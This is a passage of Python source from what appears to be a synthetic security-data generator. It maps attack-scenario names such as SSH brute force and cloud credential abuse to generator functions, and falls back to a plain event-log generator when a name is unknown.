    "SSH Brute Force → Compromise":       ScenarioEngine.ssh_bruteforce,
    "Cloud Credential Abuse":             ScenarioEngine.cloud_cred_abuse,
    "CMMC Audit Finding Chain":           ScenarioEngine.cmmc_audit,
}


def generate_scenario(scenario_name: str, count: int) -> list:
    """
    Generate a coherent scenario record set.
    Falls back to a plain security event log if the scenario name is unknown.
    """
    from .config import DISPATCH
    fn = SCENARIO_DISPATCH.get(scenario_name)
    if not fn:
        gen = DISPATCH.get("Security Event Log (EVTX)")
        return [gen() for _ in range(count)] if gen else []
    ctx = CohesionContext(scenario_name)
    return fn(count, ctx)
